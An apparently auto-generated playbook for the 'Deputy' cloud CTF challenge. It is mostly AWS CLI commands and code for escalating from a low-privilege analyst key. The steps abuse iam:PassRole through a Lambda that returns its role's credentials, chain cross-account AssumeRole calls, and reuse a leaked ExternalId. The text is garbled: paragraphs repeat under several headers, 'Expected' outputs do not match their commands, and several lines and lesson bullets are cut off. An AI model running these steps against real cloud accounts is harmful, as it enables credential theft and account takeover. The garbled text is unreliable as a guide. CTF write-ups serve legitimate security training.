# Deputy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8D4A27EBFF2B8A35`
> Repository: hax1ng/H7CTF-2026-Quals
> Original path: cloud/deputy/README.md
> Source: https://github.com/hax1ng/H7CTF-2026-Quals/blob/11c87f49008811ada1377f547849bdf95be885d7/cloud/deputy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

DeputyCorp is a cloud deployment partner your company integrated with. You've been handed a low-privilege analyst key into their account. Find out how far a careless integration really lets you go. Four flags, deeper each stage. Endpoint: http://: aws_access_key_id = AKIA...ANALYST... (placeholder handout key) aws_secret_access_key = wJalr... region = us-east-1 Author: abu

## Concept

Reproduce the documented solution for Deputy and recover the flag.

## Objective

Reproduce the documented solution for Deputy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 9/9 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Initial Analysis (command 3)
- Stage 2 — analyst → `ci-runner-role` (flag 2: `passrole`)

## Tools

python, file

## Phases

### analysis: Initial Analysis

Everything runs against the per-team instance by appending --endpoint-url http://: to each AWS CLI command. First, confirm who we are and what we can do: Enumerate the analyst's own permissions (the identity is allowed iam:Get*/iam:List*): The inline policy is the whole map of the challenge. The analyst can: iam:Get* / iam:List* (read its own policies and roles), s3:ListAllMyBuckets and read/list on deputy-analyst-scratch, lambda:CreateFunction / InvokeFunction / Get* / List*, and iam:PassRole s

```bash
aws --endpoint-url "$EP" sts get-caller-identity
# arn:aws:iam::111111111111:user/analyst
```

**Expected:** return a LastModified field for objects.

### analysis: Initial Analysis (command 2)

Everything runs against the per-team instance by appending --endpoint-url http://: to each AWS CLI command. First, confirm who we are and what we can do: Enumerate the analyst's own permissions (the identity is allowed iam:Get*/iam:List*): The inline policy is the whole map of the challenge. The analyst can: iam:Get* / iam:List* (read its own policies and roles), s3:ListAllMyBuckets and read/list on deputy-analyst-scratch, lambda:CreateFunction / InvokeFunction / Get* / List*, and iam:PassRole s

```bash
aws iam list-user-policies --user-name analyst
aws iam get-user-policy    --user-name analyst --policy-name
```

**Expected:** return a LastModified field for objects.

### analysis: Initial Analysis (command 3)

Everything runs against the per-team instance by appending --endpoint-url http://: to each AWS CLI command. First, confirm who we are and what we can do: Enumerate the analyst's own permissions (the identity is allowed iam:Get*/iam:List*): The inline policy is the whole map of the challenge. The analyst can: iam:Get* / iam:List* (read its own policies and roles), s3:ListAllMyBuckets and read/list on deputy-analyst-scratch, lambda:CreateFunction / InvokeFunction / Get* / List*, and iam:PassRole s

```bash
aws s3api list-objects-v2 --bucket deputy-analyst-scratch     # -> welcome.txt
aws s3api get-object --bucket deputy-analyst-scratch --key welcome.txt welcome.txt
```

**Expected:** return a LastModified field for objects.

### flag_recovery: Stage 2 — analyst → `ci-runner-role` (flag 2: `passrole`)

Package the leak handler (lambda_function.py), create the function as ci-runner-role via PassRole, and invoke it: The handler is deliberately trivial (see lambda_function.py): out.json comes back with the execution role's temporary credentials (values redacted): Export those creds and confirm the pivot, then read the runner-only log bucket: build.log contains flag 2:

```bash
zip -j deputy_lambda.zip lambda_function.py

aws lambda create-function \
  --function-name analyst-runner \
  --runtime python3.12 \
  --role arn:aws:iam::111111111111:role/ci-runner-role \
  --handler lambda_function.handler \
  --zip-file fileb://deputy_lambda.zip

aws lambda invoke --function-name analyst-runner --payload file://invoke.json out.json
cat out.json
```

**Expected:** [ci-runner-role] nightly deploy ok
internal marker:

### flag_recovery: Stage 2 — analyst → `ci-runner-role` (flag 2: `passrole`) (command 2)

Package the leak handler (lambda_function.py), create the function as ci-runner-role via PassRole, and invoke it: The handler is deliberately trivial (see lambda_function.py): out.json comes back with the execution role's temporary credentials (values redacted): Export those creds and confirm the pivot, then read the runner-only log bucket: build.log contains flag 2:

```python
def handler(event, context):
    return {key: value for key, value in os.environ.items() if key.startswith("AWS_")}
```

**Expected:** [ci-runner-role] nightly deploy ok
internal marker:

### flag_recovery: Stage 2 — analyst → `ci-runner-role` (flag 2: `passrole`) (command 3)

Package the leak handler (lambda_function.py), create the function as ci-runner-role via PassRole, and invoke it: The handler is deliberately trivial (see lambda_function.py): out.json comes back with the execution role's temporary credentials (values redacted): Export those creds and confirm the pivot, then read the runner-only log bucket: build.log contains flag 2:

Documented artifact:
{
  "message": "function executed; the execution role's environment credentials follow",
  "AWS_ACCESS_KEY_ID": "ASIA...REDACTED",
  "AWS_SECRET_ACCESS_KEY": "",
  "AWS_SESSION_TOKEN": "",
  "role": "arn:aws:iam::111111111111:role/ci-runner-role"
}

**Expected:** [ci-runner-role] nightly deploy ok
internal marker:

### flag_recovery: Stage 3 — `ci-runner-role` → `partner-admin-role` (flag 3: `admin`)

ci-runner-role can assume the cross-account partner admin role: Export them and read the flag vault: The same bucket also holds partner-config.json, which leaks the hardened role and its ExternalId (see partner-config.json):

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::999999999999:role/partner-admin-role \
  --role-session-name deputy-audit
# -> temporary creds for assumed-role/partner-admin-role/deputy-audit (redacted)
```

### flag_recovery: Stage 3 — `ci-runner-role` → `partner-admin-role` (flag 3: `admin`) (command 2)

ci-runner-role can assume the cross-account partner admin role: Export them and read the flag vault: The same bucket also holds partner-config.json, which leaks the hardened role and its ExternalId (see partner-config.json):

```bash
aws s3api list-objects-v2 --bucket deputy-flag-vault
aws s3api get-object --bucket deputy-flag-vault --key flag flag3
cat flag3        #
```

### flag_recovery: Stage 3 — `ci-runner-role` → `partner-admin-role` (flag 3: `admin`) (command 3)

ci-runner-role can assume the cross-account partner admin role: Export them and read the flag vault: The same bucket also holds partner-config.json, which leaks the hardened role and its ExternalId (see partner-config.json):

Documented artifact:
{
  "partner": "DeputyCorp",
  "secure_role": "arn:aws:iam::999999999999:role/partner-secure-role",
  "external_id": "Dc-2026-8f31a97c4b2e",
  "note": "partner-secure-role is our HARDENED role — callers must pass this ExternalId."
}

### flag_recovery: Stage 4 — `partner-admin-role` → `partner-secure-role` (flag 4: `externalid`)

Assume the hardened role, this time supplying the leaked --external-id: Export them and read the crown vault: Without --external-id (or with a wrong value) the assume is denied — the ExternalId condition is the only thing standing between admin and crown, and it had leaked one bucket earlier.

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::999999999999:role/partner-secure-role \
  --role-session-name deputy-secure-audit \
  --external-id Dc-2026-8f31a97c4b2e
# -> temporary creds for assumed-role/partner-secure-role/deputy-secure-audit (redacted)
```

### flag_recovery: Stage 4 — `partner-admin-role` → `partner-secure-role` (flag 4: `externalid`) (command 2)

Assume the hardened role, this time supplying the leaked --external-id: Export them and read the crown vault: Without --external-id (or with a wrong value) the assume is denied — the ExternalId condition is the only thing standing between admin and crown, and it had leaked one bucket earlier.

```bash
aws s3api list-objects-v2 --bucket deputy-crown-vault
aws s3api get-object --bucket deputy-crown-vault --key flag crown_flag
cat crown_flag   #
```

## Lessons Learned

- iam:PassRole is a privilege-escalation primitive. Being able to *pass* a role to a compute
- Compute execution-role credentials live in the environment. Any code you can run as a role
- Cross-account trust is attack surface. A single over-broad sts:AssumeRole trust turns a
- ExternalId only works if it stays secret. It's the right defense against the confused-deputy
- Tooling gotcha: the simulator omits LastModified, so high-level aws s3 ls breaks — fall
- Enumerate before you escalate: every pivot in this box was telegraphed by reading the

## Source

- Repository: `hax1ng/H7CTF-2026-Quals`
- Path: `cloud/deputy/README.md`
- Commit: `11c87f49008811ada1377f547849bdf95be885d7`
- URL: https://github.com/hax1ng/H7CTF-2026-Quals/blob/11c87f49008811ada1377f547849bdf95be885d7/cloud/deputy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
